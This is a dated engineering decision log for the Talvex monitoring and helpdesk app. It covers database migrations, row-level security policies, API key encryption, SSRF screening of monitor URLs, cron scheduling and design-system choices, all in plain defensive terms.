## 2026-07-29 — The audit log defers ticket and incident fanout to their existing trails

**Decided.** Migration 013's audit fanout covers role, key, monitor, status
page, timezone, and notification settings actions. Ticket and incident
activity stays in ticket_events and incident_events for now; the unified log
consolidates them in a later migration. Accepted at the F12 review.

---

## 2026-07-28 — Status page org enumeration is an accepted residual; migrations 011 and 012 applied together at the F9 close

**Decided.** The enumeration residual in migration 011 is accepted as shipped.
Anyone holding the public key can list the names and slugs of every org that
has enabled its status page, because the anon SELECT policy on organizations
("anon read enabled status page orgs") is table wide, gated only on
`status_page_is_public(id)`, rather than parameterized by the requested slug.

**Why.** Enabling a status page is opting into being public: the page exists
to be shared, and search engines surface the same names and slugs anyway. The
column scoped grants already cap what a listing can reveal to `id`, `name`,
and `status_page_slug`; `url`, `clerk_org_id`, and every other column stay
ungranted, and disabled orgs remain invisible.

**Affects.** Nothing today. The named future mitigation, if enumeration ever
matters: replace the table policy with a slug parameterized SECURITY DEFINER
function, so anon can resolve one known slug to its org but can never list.

**Also recorded here, on migration ordering.** F11 (migration 012, timezone)
merged to main without its apply step, so the shared project sat at migration
010 while main carried 012; the drift guard surfaced the gap during the F9
close, which is the guard working as designed. Both 011 and 012 are applied
together at that close, in filename order, so the applied history stays
ordered, replay from zero stays correct, and nothing needed repair beyond
running the apply.

---

## 2026-07-27 — The sweep runs every 5 minutes from an external scheduler, superseding the daily Vercel cron

**Decided.** The monitor sweep is no longer scheduled by Vercel Cron. An
external scheduler (cron-job.org, configured by hand in its dashboard) invokes
the sweep every 5 minutes. The `crons` block is gone from `vercel.json`. The
contract the scheduler must honor: `POST /api/cron/check-monitors` with an
`Authorization: Bearer <CRON_SECRET>` header, expecting a 200. The route now
exports POST alongside GET (same handler, same auth);
`isAuthorizedCronRequest` already accepted any caller presenting the bearer
token and fails closed without it, so no auth code changed. This supersedes
the 2026-07-23 entry "Monitor checks sweep daily on Vercel Hobby."

**Why.** Notifications (F10) landed. An alert that arrives up to a day after
the outage is not an alert, and the BRD's success metric is failure to ticket
under 90 seconds, which a daily sweep cannot approach. Vercel Hobby hard caps
cron at once per day, so timeliness had to come from outside Vercel; an
external scheduler calling an already authenticated endpoint costs nothing
and changes no application code beyond the POST export.

**Affects.** Confirmation rechecks, incident opens, auto resolves, and ticket
auto closes all tighten from daily to roughly 5 minute granularity with no
code change: the sweep was always granularity agnostic and reads each
monitor's own `interval_seconds`. **The residual:** delivery now depends on a
third party scheduler, and the status of the scheduler itself is unmonitored.
If cron-job.org stops calling, checks quietly stop; nothing watches the
watcher yet. Vercel Pro cron remains the first party alternative if that
residual ever bites.

---

## 2026-07-27 — The landing page is built now, and a master design document is the design entry point

**Decided.** The public landing page (`/`) is implemented ahead of schedule,
superseding the 2026-07-23 decision to hold it until the end of the MVP. A new
master design document, [`docs/design/DESIGN.md`](design/DESIGN.md), is now the
single entry point for the design system and screen inventory; the existing
handoffs and this log sit beneath it.

**Why.** The landing design was finished and the owner chose to ship it. It cost
little: the design was derived from the same token system the app already uses,
so it reused the palette wholesale and added only landing-specific chrome
(`.liquid-glass`, `.landing-frame`, `.landing-panel`, the hero video/overlay), a
`General Sans` display face, and one CTA shadow token. With auth, dashboard, Help,
and now landing all built, a master document was needed so the design is
discoverable from one place rather than scattered across handoffs.

**Affects.** `src/app/page.tsx` is now the real landing page (client
`_landing/hero-background.tsx` for the muted background video), not a placeholder.
General Sans is self hosted in `src/lib/fonts/`. The marketing copy only
advertises what ships: the alert channels are Email, Discord, and recovery
alerts, matching BRD F10 — **not** SMS or quiet hours, which are not built, and
which the earlier draft wrongly promised. Product shots are the real
`dashboard-home-dark` / `get-help-dark` screenshots. `tests/design-tokens.test.ts`
still passes unchanged; no new colour tokens were needed.

---

## 2026-07-25 — The product is dark only; light mode removed

**Decided.** Talvex ships dark only. The light theme, the theme toggle, and the
pre paint theme script are gone; `data-theme="dark"` is set statically on
`<html>`, and the `:root` tokens in `src/app/globals.css` are the single palette.
This supersedes the 2026-07-24 decision that kept light mode in scope.

**Why.** The design is dark first, and light mode caused two real problems: a
visitor on a light mode OS saw a washed out light adaptation instead of the
intended design, and every surface carried a second set of token values plus
`[data-theme="light"]` overrides that had to stay correct. Removing light
collapses the theme system to one palette and deletes a class of failure modes.
Alongside it, the fragile arbitrary utilities (`shadow-[var(--shadow-card)]`,
`animate-[fadeUp…]`, `bg-[image:var(--accent-gradient)]`) became first-class
`@theme` utilities (`shadow-card`, `animate-fade-up`, `animate-pulse-dot`,
`bg-accent-gradient`), so Tailwind v4 under Turbopack emits them deterministically
and the dev stylesheet stops going stale as screens are added — which is what
made the running app look unstyled while the production build was correct.

**Affects.** There is no `[data-theme="light"]` anywhere; `tests/design-tokens.test.ts`
runs its AA and reserved color checks for the dark palette only. The auth screens
are dark only too (no toggle). If light mode is ever wanted again it is fresh,
deliberate work, not a maintained overlay.

---

## 2026-07-24 — Light mode stays in scope; every design token carries both themes, guarded in both

**Decided.** Light mode is a supported, in scope mode of the product, not a
deferred idea. The design handoff prototype was authored dark only and its
README called light mode "never designed" (open question 1); that framing is
stale against this codebase. Light mode already ships here: the theme toggle,
the pre paint theme script, Clerk theming, and light screenshots for every
screen. Every design token added from here on gets values in both the dark
`:root` and the `[data-theme="light"]` override, and `tests/design-tokens.test.ts`
asserts WCAG AA on the text pairs in both themes. Wiring a token dark only
would silently regress a live feature, so it is not allowed.

**Why.** The reskin adds a batch of tokens (flat card surface, dividers,
tiles, secondary and chip text, status washes, card shadow, a fuller type and
radius scale, a glass chrome class). Treating light as out of scope, as the
prototype implies, would have let those tokens ship without light values and
without contrast coverage, breaking the light theme that users already have.
The honest reading is that the prototype is behind the repo, not that the repo
should follow the prototype. The handoff README was reconciled to say so
rather than implemented against.

**Affects.** Adding or changing a color or surface token means providing both
theme values; adding a text token means adding its pair to the AA test so both
themes are guarded. Naming stays semantic; see the tokens in
`src/app/globals.css`.

**Status washes are a sanctioned exception to the reserved color rule.** The
fills `--wash-up`, `--wash-down`, and `--wash-accent` are translucent tints
derived from the status colors, so they are green and red on purpose. They stay
rgba because a wash needs alpha; that is the correct value format, not a way
around the guard. The tokens test now scans rgba as well as hex and permits
these tokens by name, so a colored value can no longer hide behind the alpha
syntax. The guard came out stricter, not quieter.

---

## 2026-07-24 — The Get help route is /dashboard/help, with a permanent redirect from the old path

**Decided.** The end user help feature lives at `/dashboard/help` (and
`/dashboard/help/ticket`). It was previously `/dashboard/get-help`. A permanent
redirect in `next.config.ts` sends `/dashboard/get-help/:path*` to
`/dashboard/help/:path*` so the old path keeps working. The feature's visible
name stays "Get help"; only the route path changed.

**Why.** The redesign begins here, and the route rename lands first so the
design PRs that follow all target one stable path. `help` reads cleaner in the
URL, matches how the nav and pages already speak ("Get help" the action, "help"
the place), and drops the hyphen from the path. The redirect is permanent
because the old path may already be bookmarked or linked, and a design reskin
should not break a link someone saved.

**Affects.** New links point at `/dashboard/help`. The eight internal
references (layout nav, the two tickets page buttons, the incident detail
create ticket href, the chat and tickets action redirects, and the two help
page internal links) were updated in one move. Anything added later should use
the new path; the redirect covers stragglers, not new code.

---

## 2026-07-24 — CI fails a build when a merged migration is not applied to the shared project

**Decided.** A third CI job, `migration-drift`, compares three sets on every
pull request and every push to main: the migration versions on the base branch,
the versions in the checkout, and the versions the shared Supabase project
records in `supabase_migrations.schema_migrations`. A migration that is already
merged but not applied fails the build. So does a version the database records
that no file in the repository explains.

**Why.** Twice in two days, merged code assumed schema the live database did not
have, and the first symptom both times was a 500 in front of a user
(docs/DEPLOY_LOG.md, Phase 1 Task 5). A migration file is a promise; nothing was
checking that the promise was kept. Reviewers cannot see the state of a database
in a diff, so the check has to be mechanical.

**What it deliberately does not do.** It never fails a PR for the migration that
PR adds. That migration has not merged, so it is not yet a promise; it is
reported as pending instead. Only the base branch's migrations are held to the
standard, which is what makes drift catchable before merge rather than after.
The implied workflow is apply, then merge: apply the new migration to the shared
project while the PR is open (the guard then reports it as already applied), so
main is never briefly ahead of the database.

**Affects.** The comparison lives in `scripts/check-migration-drift.mjs` as a
pure function, unit tested in `tests/migration-drift.test.ts`, with git and psql
supplying the real readings in CI. The job needs one repository secret,
`SUPABASE_DB_URL`, set on 2026-07-24; the guard has been armed since, with no
`--allow-unconfigured` escape hatch. A missing or broken secret now fails the
job rather than warning, because a guard that quietly stops guarding is worse
than no guard: it reads as "no drift" when it means "not checked".

**Use the session pooler string, not the direct connection.** Direct connections
(`db.<ref>.supabase.co`) are IPv6 only and GitHub Actions runners are IPv4 only,
so the direct string fails to connect on every run. That failure looks different
from a drift failure, which is the point: connection problems say so.

---

## 2026-07-24 — The remote migration history was repaired to match the local files, which are the source of truth

**Decided.** The shared project's `supabase_migrations.schema_migrations` was
rewritten so its versions match `supabase/migrations/` exactly: the five drifted
stamps (001 to 004 and 006) were moved onto their local file versions, and 007
and 008, applied by hand in the SQL editor and never recorded, were inserted.
Where the two disagreed, the file won.

**Why.** The drift is what made `supabase db push` unusable, which is what
forced every migration to production through the SQL editor by hand, which is
what caused the drift. Breaking that loop is the precondition for the guard
above being anything other than a permanently red check.

**How, and what was not touched.** The repair was `update` on the `version`
column plus two inserts, not delete and reinsert, so the recorded `statements`
(what actually ran, in some cases retyped rather than pushed) survive as
forensic history. No schema, no policy, and no row outside the history table
changed. Before stamping 007 and 008 applied, their objects were verified
present on the remote: both tables, all four policies, every function, the
`tickets.conversation_id` column and the `tickets_single_origin` constraint.

**Affects.** `db push` is now the way schema reaches production. The SQL editor
dance is retired; using it again recreates exactly the state this repaired.

---

## 2026-07-24 — Migrations 001 and 002 carry explicit GRANTs; auto exposure is gone

**Decided.** Migration 009 backfills the table and function grants that
`organizations`, `org_members`, `clerk_active_org_id()` and
`clerk_is_org_admin()` never had, completing the 2026-07-23 GRANTs decision.
`auto_expose_new_tables` is removed from supabase/config.toml, ahead of its
2026-10-30 upstream removal. Every table and function in the schema now states
its own privileges.

**Why it mattered more than bookkeeping.** Auto exposure had granted ALL
privileges to `anon` **and** `authenticated` on both tables. Only RLS stood
between an anonymous caller and a write, because neither table has a single
policy naming anon. That was one policy mistake away from being real, and it
would have failed closed in the other direction on 2026-10-30, when both tables
would have silently stopped being reachable.

**The judgement call.** The backfill preserves migration 001's stated intent
rather than tightening past it: admins keep the insert and update on
`org_members` that 001's policies were written for, narrowed to columns
(`role` on update, so a role can be corrected but a membership cannot be
reassigned to another person or another org). Narrowing grants is not licence to
quietly remove a capability the schema already granted; that would be a
behavior change wearing a housekeeping label.

**Affects.** `tests/isolation/org-table-grants.test.ts` proves the verb layer:
anon is refused outright (42501, not an empty array), organizations is read only
for every session, membership deletion is webhook only, and a signed in session
still reads its own org, which guards the EXECUTE revoke on the claim helpers
from failing every policy closed. The local stack now proves the grants are
complete on every `db reset`: without auto exposure, a table whose migration
forgets its GRANTs fails the isolation suite immediately.

---

## 2026-07-24 — Support chat is a workplace record, admin visible, and disclosed, superseding the personal privacy default

**Decided.** Chat conversations and their messages are org visible workplace
records, not private to the person who wrote them. Org admins (per
`org_members.role`) can read every conversation in their org; a member reads
only their own. This supersedes the personal privacy default considered during
design (that a chat would be private to its author). The chat surface carries
one quiet, honest line stating it: "Conversations are visible to your IT team."

**Why.** The chat is first line IT support inside a workplace, not a personal
assistant. The team that fixes the problem needs to see what was asked and what
the assistant advised, the same way they see tickets. Hiding transcripts from
admins would break escalation (the ticket's reference card links through to the
full transcript as the source of truth) and would be dishonest by omission. The
right answer is disclosure, not secrecy: tell people plainly, once, on the
surface, and make the record useful.

**How it is encoded.** `chat_conversations` select policy is exactly the ticket
shape: `created_by = clerk_user_id() or is_org_admin(org_id)`, org scoped.
`chat_messages` ride that visibility (`conversation_id in (select id from
chat_conversations)`), so there is one rule, not two copies. Proven in
`tests/isolation/chat-isolation.test.ts`: admin of A reads member conversations,
member One cannot read member Two's, org B reads nothing, both claim shapes.

**Affects.** Any future analytics or reporting over conversations inherits admin
visibility. If a genuinely private support channel is ever wanted, it is a new
surface with its own policy, not a change to this one. The disclosure line is
load bearing for the honesty of the model and must not be removed.

---

## 2026-07-24 — BYOK only for MVP; keys encrypted at the application layer, ciphertext never leaves the server

**Decided.** AI support chat is bring your own key only for the MVP. Each org
adds its own provider key (Anthropic, OpenAI, or Google); there is no managed
Talvex key serving customers and no managed tier. An org with no key sees a
calm explainer and only the ticket path in Get help. The managed tier arrives
later with usage metering (BRD F11), not now.

**Why.** Managed AI means Talvex pays for inference and must meter and bill it;
that is a whole billing surface (BRD F13) not in Phase 1. BYOK removes the
margin risk entirely and is the product's differentiator (BRD section 7). Cheap
default models per provider are hardcoded this task (`claude-haiku-4-5`,
`gpt-4o-mini`, `gemini-2.0-flash-lite`); per org model choice is future work.

**How the key is protected (the design a reviewer can check against the code).**
The plaintext key is encrypted with AES 256 GCM in `src/lib/chat/encryption.ts`
BEFORE it reaches Postgres, using `API_KEY_ENCRYPTION_SECRET` (32 bytes, server
env only, documented by name in `.env.example`, never in the repo or database).
The `org_api_keys` table stores ciphertext, provider, and the last four
plaintext characters for display. The `encrypted_key` column is withheld from
the authenticated SELECT grant, so no user session, not even an admin's, can
read the ciphertext through RLS; only the service role can, and it decrypts in
request scope at the moment of a provider call, never caching or storing the
plaintext. Key management is admin only at the database (`is_org_admin()`, the
column not the claim), and every action writes an append only trail via a
trigger, the `ticket_events` pattern. Nothing key shaped is ever logged: not
the key, ciphertext, headers, or request/response bodies, and provider errors
scrub to a status based remediation. GCM is authenticated, so a tampered
ciphertext fails rather than decrypting to garbage.

**Affects.** Rotating `API_KEY_ENCRYPTION_SECRET` invalidates every stored key
(they must be re added); a future rotation scheme would re encrypt under a new
secret, which the `v1.` format prefix leaves room for. The managed tier, when
it lands, adds a platform key path and metering but does not change this
vault. Anything that ever needs to read a provider key must go through the
service role, `src/lib/chat/key-vault.ts`, never a user session. Proven in
`tests/isolation/api-key-isolation.test.ts` and `tests/encryption.test.ts`.

## 2026-07-23 — Member linking is allowed at the database; the Create ticket button is admin only in the UI only

**Decided.** The incident to ticket bridge (Phase 1 Task 4) adds a nullable
`tickets.incident_id`. On the question the ruling left open, whether a
non admin member may create a ticket carrying an incident_id for their own
org, the answer is **allow**. The insert with check permits any member to
link, as long as the incident belongs to the same organization; it does not
gate linking on `org_members.role`. The Create ticket button on incident
detail is admin only, but that is a UI affordance, not a database boundary.

**Why.** The link is harmless same org metadata. A member already sees every
incident in their org (migration 004: incident visibility is org wide), so a
ticket that references one they can already see reveals nothing new and
grants no capability. The ticket insert policy is deliberately role agnostic
("any member creates tickets in their own org, as themselves"); adding an
admin gate only on the incident_id branch would thread role logic into the
creation path for no security gain. The boundary that actually matters,
cross org linkage, is enforced regardless of role and is the one new attack
surface this task introduces.

**How it is encoded.** The with check gains one clause:
`incident_id is null or incident_id in (select id from public.incidents)`.
That subquery runs under the caller's own RLS, so it is exactly the incidents
this session may see, which for org wide incident visibility is exactly the
incidents in the active org. The ticket's own `org_id` is already pinned to
the active org by the existing clause, so a passing incident is provably in
the same org as its ticket. This mirrors the ticket_comments "on a ticket you
can see" pattern rather than inventing a second mechanism. `incident_id` is
in the insert column grant but NOT the update grant, so the link is fixed at
birth and no one, admin included, can rewrite it.

**Affects.** Org B cannot mint a ticket pointing at org A's incident: A's
incident is not in B's visible set, so the with check fails. A member of A
also cannot link to an incident they cannot see. Both are proven in
`tests/isolation/incident-ticket-link-isolation.test.ts` under both claim
shapes, alongside the allow decision (a plain member seeds the linked ticket
through their own RLS session) and the immutability of the link. If incident
visibility ever narrows below org wide (per member scoping), revisit this
clause: "visible to you" would stop meaning "in your org", and the link
integrity rule wants the latter. No status coupling exists in either
direction; the reference cards read the other side's current status live and
nothing writes across the boundary.

---

## 2026-07-23 — Monitor checks sweep daily on Vercel Hobby; per monitor intervals are aspirational until Pro

**Decided.** Monitor checks run as one cron sweep: a single Vercel Cron
schedule invokes `/api/cron/check-monitors`, which checks every active
monitor whose own interval has elapsed. On the Hobby plan the schedule is
`0 6 * * *`, because Hobby hard caps cron at once per day (finer expressions
fail deployment, and timing is only per hour precise, so 06:00 fires
anywhere in 06:00 to 06:59 UTC).

**Why.** The Phase 1 Task 1 ruling accepted free tier granularity outright.
The sweep is granularity agnostic: it reads each monitor's
`interval_seconds` and checks what is due, so the code is already correct
for any schedule. Only the schedule line embodies the cap.

**Affects.** Until the project moves to Vercel Pro, every monitor is
checked at most once a day regardless of its configured interval, uptime
percentages are computed from one or two checks per day, and "response
time" is a daily sample. The incidents task (next) must not assume fresh
checks exist. Upgrading is a one line edit to `vercel.json` plus nothing
else. The route requires the `CRON_SECRET` bearer token and fails closed
when the variable is unset, so a new environment that forgets the variable
gets a silent cron 401, not an open endpoint; the variable is documented in
`.env.example` and must be set in Vercel by hand.

---

## 2026-07-23 — Migrations carry explicit GRANTs from 003 onward

**Decided.** Migration 003 is the first to state table and function grants
explicitly: revoke everything from `anon` and `authenticated` first, then
grant back exactly the verbs each role needs. Every future migration that
creates a table or function does the same. The pattern for cron written
tables: `authenticated` gets select only (RLS filters rows on top),
`service_role` gets all, `anon` gets nothing.

**Why.** Both the local stack's `auto_expose_new_tables` and the remote
project's automatic privileges for API roles are deprecated behavior with a
removal date (2026-10-30, tracked in supabase/config.toml). Tables relying
on auto exposure stop being reachable when that lands. Explicit grants also
say what each role can do where the reviewer is already reading policies.

**Affects.** Tables from migrations 001 and 002 (`organizations`,
`org_members`) still lean on auto exposure; they need a grants backfill
migration before the config flag can be removed, and that flag must stay
until then. Grant checks are also verb level security the isolation suite
exercises: the monitor suite asserts a member session cannot insert into
`monitor_checks` at all, which is the grants and the absent policy working
together.

---

## 2026-07-23 — SSRF screening runs at check time; DNS rebinding is an accepted residual

**Decided.** Monitor URLs get two validation layers. At save time, the data
layer accepts only http/https with no embedded credentials (syntax only).
At check time, before every request including every redirect hop, the cron
path resolves the hostname and refuses any target in private or internal
address space: localhost names, RFC 1918, loopback, link local, CGNAT
100.64/10, 0/8, and the IPv6 equivalents (::1, ::, fc00::/7, fe80::/10,
fec0::/10, IPv4 mapped forms). The decision table lives in
`src/lib/db/monitor-url.ts` and is pinned by `tests/monitor-url.test.ts`.

**Why.** Checks fetch user supplied URLs from our infrastructure, so a URL
resolving to internal space would let a tenant probe our network (the cloud
metadata address 169.254.169.254 being the classic target). The screen runs
at check time, not save time, because DNS answers change after save;
save time screening would be a time of check / time of use hole.

**Affects.** One residual risk is accepted and documented in
`src/lib/monitoring/check.ts`: the guard resolves the name and fetch then
resolves it again, so an attacker flipping DNS between the two lookups
(rebinding) could still reach an internal address. Closing it fully means
pinning the connection to the vetted IP, which conflicts with TLS SNI and
Host handling; revisit in Phase 2 with the other check hardening (keywords,
certs, regions). Anything else that ever fetches user supplied URLs (status
page logos, webhook targets, integrations) must reuse this same screen.

---

## 2026-07-23 — One Supabase project backs every environment, until the first customer

**Decided.** A single Supabase project (ref `rdfuzadtraxzrrthhnnp`) backs local
development, Vercel preview, and production. The isolation suite is the only
exception: it runs against an ephemeral local stack (see the 2026-07-22 entry
below) and never touches this project.

**Why.** Separate projects per environment cost setup and a second set of
secrets for a build with no users yet. The boundary that matters is between
organizations, and RLS enforces that inside one project regardless of
environment.

**Affects.** Anything written through the deployed Clerk webhook lands in the
same rows the local app reads. Task 7 proved this live: creating a temp org on
the dev Clerk instance inserted real rows, because the webhook endpoint points
at the Vercel URL, and deleting the org removed them again. Accepted until the
first real customer; production moves to its own project before anyone else's
data lives here.

---

## 2026-07-23 — Clerk's generated org avatar is left as rendered

**Decided.** The violet gradient identity avatar Clerk generates for
organizations without a logo is not restyled. It is the one element on the
select org and dashboard screens sitting outside the palette.

**Why.** It is identity content, not chrome: a real uploaded org logo replaces
it. Forcing it into the palette would also desaturate genuine customer logos
once those exist, which is worse than one placeholder tile. It breaks no rule;
violet is not a status color (green, amber, and red stay reserved for status
meaning).

**Affects.** Org logo upload in a later phase resolves this on its own. Until
then, reviewers see a violet tile by design, not by oversight.

---

## 2026-07-23 — Landing page stays at the end of the MVP, reaffirmed

**Decided.** The public marketing landing page is built last, after Phase 1
features exist, exactly where docs/PHASE_0_PLAN.md and the BRD place it. A
queued agent task to build it early (7b) was cancelled and its tracking note
deleted.

**Why.** A landing page written before the product it advertises exists would
invent screens, metrics, and claims the features then have to catch up to. The
Task 7 design system is the reusable material it will be assembled from when
the time comes; nothing is lost by waiting.

**Affects.** Phase 0 ends with PR #7. The root route stays the plain
placeholder. Phase 1 (monitors, tickets, chat) is the next work and starts on
an explicit kickoff, not by drifting into it.

---

## 2026-07-22 — Phase 0 ships on a Clerk development instance, and what that costs

**Decided.** The Phase 0 production deploy runs at
`https://talvex-chi.vercel.app` on Clerk **development** keys (`pk_test_`). No
domain was purchased. The plain `talvex.vercel.app` subdomain is taken by
another account and returns 451, so Vercel's auto assigned
`talvex-chi.vercel.app` is the "nearest available" name Task 6 allows.

**Why.** A Clerk production instance requires DNS records (`clerk.<domain>`,
`accounts.<domain>`, and email records) on a domain you control. Those records
cannot be added to a `*.vercel.app` subdomain because Vercel owns that zone. So
"production deploy on the free vercel.app subdomain" and "Clerk production
instance" are mutually exclusive; one of them had to give. BRD section 9.1
budgets the domain at roughly 12 dollars a year and defers it until there is a
reason to look professional to a paying stranger, so the domain gave.

**What it actually costs, including one thing we did not anticipate.** The
known costs were a Clerk development banner, a Google consent screen showing an
`accounts.dev` domain, and a development instance user cap. Verification of the
live deploy turned up a fourth, larger one: **protected routes return 404 to
signed out visitors instead of redirecting to sign in.** The response carries
`x-clerk-auth-reason: protect-rewrite, dev-browser-missing`. A development
instance establishes session context on a deployed domain through a dev browser
token; with no token present, `auth.protect()` rewrites to 404 rather than
redirecting. This contradicts the behaviour `src/proxy.ts` documents and that
the Task 3 test proves, both of which are correct on localhost and on a
production instance. A visitor entering through the home page and signing in is
unaffected, because the handshake sets the token; only a cold deep link to
`/dashboard` or `/select-org` hits it.

**Affects.** The live URL is usable as a demo but is not yet the portfolio
artifact BRD C5 wants, and the Phase 0 definition of done ("a stranger can
visit the live URL, sign in with Google, create an organization") holds only
for a stranger who starts at the home page. Upgrading is a self contained
sequence, not a rewrite: buy a domain, point it at the Vercel project, create a
Clerk production instance with our own Google OAuth credentials, re register the
new Clerk domain in Supabase third party auth (the third party auth entry
below), reissue the Clerk environment variables in Vercel, and recreate the
webhook endpoint against the new instance. The RLS claim pattern does not
change, so no migration is involved. Until then, do not read the deployed 404
as a routing bug; it is this decision showing through.

---

## 2026-07-22 — Isolation is proven against an ephemeral local Supabase stack with self minted JWTs

**Decided.** The tenant isolation suite (`tests/isolation/`) runs against a
local Supabase stack started by the pinned CLI (`supabase` in devDependencies,
exact version), both on developer machines and in CI. `supabase/config.toml`
starts only Postgres, Kong, PostgREST, and GoTrue; migrations apply from zero
on every start. GoTrue is never called by the tests, but disabling it also
removes the auth schema helpers (`auth.jwt()`) that every RLS policy reads,
so it runs. The tests mint their own HS256 JWTs with the CLI's fixed, published
local development secret, carrying the Clerk claim shapes from the entry
below, one token per shape. CI holds no cloud credentials of any kind. When
the stack is not running the suite fails loudly with the command that fixes
it; it never skips.

**Why.** RLS can only be proven by a real Postgres and a real PostgREST
evaluating the real policies under a real token; mocks would prove nothing.
The alternatives all put credentials somewhere: pointing CI at the real
project puts the RLS bypassing service role key in GitHub secrets and writes
test rows into the production bound database on every PR; a persistent cloud
test project still needs secrets, pauses after a week idle on the free tier
(silently bricking CI), and drifts. The local stack needs neither Clerk nor
Supabase accounts because the policies never talk to Clerk: they read claims
from whatever verified JWT arrives, so a token signed with the stack's own
secret and shaped like Clerk's exercises exactly the production code path.
Self minting also lets the suite test BOTH claim shapes of the coalesce,
which no single real Clerk token can do. Bonus: every PR now proves the
migrations replay cleanly from an empty database.

**Affects.** Every tenant table added after this gets its cases in
`tests/isolation/` against this stack (CLAUDE.md rules 2 and 8). Running the
full test suite now requires Docker plus `npm run db:start`; after a new
migration, `npm run db:reset`. CI's quality job boots the stack (a few
minutes of image pulls per run; image caching is a known future optimization,
weakening the test is not). The local dev JWT secret literal in
`tests/isolation/local-stack.ts` is intentionally committed with a gitleaks
allow marker: it is a published constant shared by every local Supabase stack
in the world, not a credential. If the local stack ever moves to asymmetric
signing keys, `TALVEX_TEST_SUPABASE_JWT_SECRET` is the escape hatch.

---

## 2026-07-21 — Every session carries an organization: hidePersonal on the switcher

**Decided.** The organization switcher in the dashboard header is rendered with
`hidePersonal`, so a user cannot select a personal workspace. Clerk's instance
config backs this up with `force_organization_selection` enabled. Every
authenticated session therefore has an active organization.

**Why.** Tenancy is not a UI preference here, it is the thing the database
relies on. Every RLS policy reads the organization claim from the Clerk token,
using the pattern in the entry below:

```sql
organization_id = (select coalesce(auth.jwt()->>'org_id', auth.jwt()->'o'->>'id'))
```

A personal workspace produces a session with no organization id. That claim
then resolves to null, the predicate matches nothing, and every query silently
returns zero rows. The failure looks like an empty dashboard rather than an
error, which is the worst kind: it is indistinguishable from a tenant that
genuinely has no data, so it would be diagnosed as a bug in whatever feature
happened to be on screen. Closing the hole at the session boundary means no
query is ever issued without a tenant to scope it to.

**Affects.** The data layer in `src/lib/db/` from Task 4 onward may treat an
active organization as a precondition rather than an optional value, but it
must not assume the invariant holds silently. `hidePersonal` is a UI control,
and UI controls are not a security boundary: it stops the switcher offering a
personal workspace, it does not stop a request arriving without an org. Task 4
still needs an explicit server side decision, redirect or hard error, for a
request whose token has no organization id. `src/app/dashboard/page.tsx`
currently surfaces the active `userId`, `orgId`, and `orgRole` so a session
missing its organization is visible immediately rather than at query time.

---

## 2026-07-21 — Clerk to Supabase auth path: third party auth, not JWT templates

**Decided.** Clerk is wired to Supabase as a third party auth provider. The
Clerk session token is passed directly as the Supabase access token, via the
`accessToken` option on the Supabase client. We do not create a Supabase JWT
template in Clerk, and we do not copy the Supabase JWT secret into Clerk.

**Why.** The older Clerk integration with Supabase, which used a configurable
JWT secret and a Clerk JWT template, was deprecated on 1 April 2025 and is no
longer recommended. Third party auth is the supported path.
Reference: https://supabase.com/docs/guides/auth/third-party/clerk

**The claim pattern every tenant policy uses.** Clerk puts the active
organization id in the token. Two claim shapes exist, the legacy `org_id` and
the v2 `o.id`, so policies must read both:

```sql
organization_id = (select coalesce(auth.jwt()->>'org_id', auth.jwt()->'o'->>'id'))
```

The role check follows the same dual shape:

```sql
((select auth.jwt()->>'org_role') = 'org:admin') or ((select auth.jwt()->'o'->>'rol') = 'admin')
```

The `coalesce` is not optional. Dropping it silently breaks isolation for
whichever claim shape is not handled.

**Affects.** Every RLS policy written from Task 4 onward, both tables in
migration 001 and every tenant table after them. Also the data layer in
`src/lib/db/`: queries must run through a request scoped client carrying the
user's Clerk token, because a client built with the service role key bypasses
RLS entirely. The service role client stays a separate, narrowly used export.

---

## 2026-07-21 — CI secret scan needs an explicit permissions block

**Decided.** The `secret-scan` job in `.github/workflows/ci.yml` declares its
own permissions, `contents: read` and `pull-requests: write`, and nothing more.

**Why.** The job failed in 8 seconds with HTTP 403, "Resource not accessible
by integration". GitHub now issues a read only workflow token by default, so
gitleaks could not list the pull request's commits or write findings back onto
the PR. The first suspected cause, that gitleaks-action requires a paid
license for organization owned repositories, was wrong: that limit is real for
org owned repos but was not what failed here, and this repo is owned by a
personal account. Diagnosing from the job log rather than the assumption is
what found it.

**Affects.** Any future workflow job that calls the GitHub API needs the same
treatment: grant the narrowest scopes on that job instead of loosening the
repository wide default. The `quality` job keeps the restrictive default.

---

## 2026-07-21 — .gitignore exception for .env.example, backed by a test

**Decided.** `.gitignore` keeps the `.env*` pattern from create-next-app and
adds `!.env.example` immediately after it.

**Why.** Task 1 requires a committed `.env.example` documenting every variable
name. The generated `.env*` pattern would have ignored that file silently, so
the template would never have reached the repository while appearing to be
present locally. Real env files stay ignored; only the placeholder template is
tracked.

**Guarded by a test, not by discipline.** `tests/env-hygiene.test.ts` asserts
the ignore rules hold, that every required variable is documented, that the
template carries only placeholder values, and that no `NEXT_PUBLIC_` name
contains `SECRET`, `SERVICE_ROLE`, or `PRIVATE`. It was verified as a real
guard: planting a realistically shaped `sk_test_` key in `.env.example` makes
it fail, and removing the key makes it pass. A test that cannot fail proves
nothing, so new hygiene rules added here get the same negative check.

**Affects.** Adding an environment variable now means updating `.env.example`
and the list in that test, or CI fails. This is intentional.
